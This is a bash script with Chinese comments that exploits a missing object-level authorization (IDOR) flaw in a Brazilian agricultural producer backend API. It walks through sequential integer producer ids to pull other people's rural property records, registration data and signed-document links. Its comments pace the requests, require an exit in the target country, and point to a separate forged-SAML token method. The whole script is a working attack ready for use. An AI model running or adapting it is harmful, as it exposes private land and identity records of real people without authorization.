#!/bin/bash
# Agro produtores/backend 对象级授权缺失（IDOR）：任意整数 producer id 读他人农村地产登记档案
# 依赖：curl、python3；出口必须在目标国家（本例 region-BR）。请求间隔 >=5s。
# token 获取（无签名 SAML + 裸 CPF NameID -> 业务角色）见 kb 1778 / 1761，本脚本从"已有角色 token"开始。

APP="${APP:-https://<AGRO_HOST>}"           # 例：https://agro.<domain>
B="$APP/produtores/backend"
TOK="${TOK:?需要带业务角色的 access_token}"
TOK0="${TOK0:-}"                              # 可选：0-role client_credentials token，做角色门对照
H_ID=(-H 'identidade: consumidor_teste' -H 'intencao: teste')

call() { # call <outfile> <hdrfile> <url> [extra headers...]
  local o="$1" h="$2" u="$3"; shift 3
  curl -sS --noproxy '*' -m 40 -D "$h" -o "$o" -w '%{http_code} %{size_download} %{content_type}\n' \
       -H "Authorization: Bearer $TOK" "${H_ID[@]}" "$@" "$u"
}

echo '== 1) 三态定性：匿名 / 0-role / 角色 =='
U="$B/v1/documentos?idBemRenda=1&secao=IMOVEL_RURAL"
echo -n 'anon  : '; curl -sS --noproxy '*' -m 40 -o /dev/null -w '%{http_code} %{size_download}\n' "$U"
if [ -n "$TOK0" ]; then
  echo -n '0role : '; curl -sS --noproxy '*' -m 40 -o /dev/null -w '%{http_code} %{size_download}\n' \
     -H "Authorization: Bearer $TOK0" "$U"
fi
echo -n 'role  : '; call b_doclist.json h_doclist.txt "$U"; sleep 5
# 期望：401 0 / 403 105 {"status":"FORBIDDEN","mensagem":"Acesso negado"} / 200 2 []

echo '== 2) 阴性对照：token 主体名下是否有资产 =='
echo -n 'my producers: '
curl -sS --noproxy '*' -m 40 -H "Authorization: Bearer $TOK" "${H_ID[@]}" \
  "$B/v1/tecnicos/logado/produtores?limite=3" -o b_me.json -w '%{http_code} %{size_download}\n'
python3 - <<'PY' 2>/dev/null || true
import json
try:
    d=json.load(open('b_me.json'))
    print('  totalElements =', d.get('totalElements'))
except Exception: pass
PY
sleep 5

echo '== 3) IDOR：按整数 id 读他人 imoveis-rurais =='
# 小整数 id 直接顺序遍历即可；先从 1,100,1000,2500 这类样本定性命中
for ID in "${IDS:-100 1000}"; do
  printf 'id=%-6s ' "$ID"
  call "b_imv_$ID.json" "h_imv_$ID.txt" "$B/v1/produtores/$ID/imoveis-rurais"
  python3 - "$ID" <<'PY' 2>/dev/null || true
import json,sys
try:
    d=json.load(open('b_imv_%s.json'%sys.argv[1]))
    if isinstance(d,list) and d:
        x=d[0]
        print('   n=%d  sample: id=%s matricula=%s descricao=%s loc=%s area=%s cibNirf=%s' % (
            len(d), x.get('id'), x.get('matricula'), x.get('descricao'),
            x.get('localizacao'), x.get('areaTotal'), x.get('cibNirf')))
    else:
        print('   empty list / not a list ->', type(d).__name__)
except Exception as e:
    print('   parse fail:', e)
PY
  sleep 5
done
# 判据：200 + application/json + 数组元素含 matricula/cibNirf/areaTotal/locality；
#       配合步骤 2（本人 totalElements=0）即可定性为越权，排除"返回本人数据"与 mock。

echo '== 4) 扩面（可选）：dados-cadastrais 与 cadastro-assinado =='
for ID in "${IDS:-100 1000}"; do
  printf 'dados %-6s ' "$ID"
  call "b_dados_$ID.json" "h_dados_$ID.txt" "$B/v1/produtores/$ID"; sleep 5
  printf 'assin %-6s ' "$ID"
  call "b_assin_$ID.json" "h_assin_$ID.txt" "$B/v1/produtores/$ID/cadastro-assinado"; sleep 5
done
# cadastro-assinado 常回 GED 文件 id，再走 /v1/documentos/<id> 下载链（见 kb 1778 第 7 段）。

# 输出判据矩阵：
#   无 Authorization                -> 401（匿名基线）
#   0-role client_credentials token -> 403 Acesso negado（角色门生效）
#   角色 token + 不存在 id          -> 404
#   角色 token + 存在 id            -> 200 + 真实业务 JSON（IDOR）